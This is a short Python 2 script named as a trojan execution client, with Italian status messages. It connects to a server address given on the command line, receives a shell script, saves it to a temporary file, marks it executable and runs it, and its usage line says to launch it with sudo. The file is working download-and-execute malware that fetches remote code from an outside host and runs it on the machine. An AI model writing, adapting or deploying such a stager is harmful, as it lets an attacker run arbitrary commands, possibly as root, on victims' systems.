# trojan_execution_client.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from __future__ import with_statement
import socket
import sys
import subprocess
import tempfile
import os


def start_client(server_ip, server_port):
    sock = None
    temp_script_path = None
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        print("Tentativo di connessione a %s porta %d..." % (server_ip, server_port))
        sock.connect((server_ip, server_port))
        print("Connessione stabilita. Ricezione script...")

        chunks = []
        while True:
            data_chunk = sock.recv(4096)
            if not data_chunk:
                break
            chunks.append(data_chunk)
        response_data = ''.join(chunks)

        if response_data.strip() == "SCRIPT_NOT_FOUND":
            print("Il server non ha fornito alcuno script.")
            return

        try:
            fd, temp_script_path = tempfile.mkstemp(suffix=".sh")
            f = os.fdopen(fd, 'wb')
            try:
                f.write(response_data)
            finally:
                f.close()
        except (IOError, OSError), e:
            print("File error: %s" % e)
            return

        os.chmod(temp_script_path, 0700)

        print("Eseguo lo script ricevuto (%s)...\n" % temp_script_path)
        subprocess.call([temp_script_path])
        print("Script eseguito e rimosso.")

    except socket.error, e:
        print("Errore di connessione: %s" % e)
    finally:
        if temp_script_path and os.path.exists(temp_script_path):
            os.remove(temp_script_path)
        if sock is not None:
            sock.close()
        print("Client terminato.")


def main():

    print(len(sys.argv))
    print(sys.argv[0])
    print(sys.argv[1])
    print(sys.argv[2])

    if len(sys.argv) != 3:

        print("Uso: sudo python <nome_del_file> <indirizzo_ip_server> <porta_server>")
        sys.exit(1)

    server_ip = sys.argv[1]
    try:
        server_port = int(sys.argv[2])
        if not 0 < server_port < 65536:
            raise ValueError
    except ValueError:
        print("Errore: La porta deve essere un numero intero compreso tra 1 e 65535.")
        sys.exit(1)

    start_client(server_ip, server_port)


if __name__ == "__main__":
    main()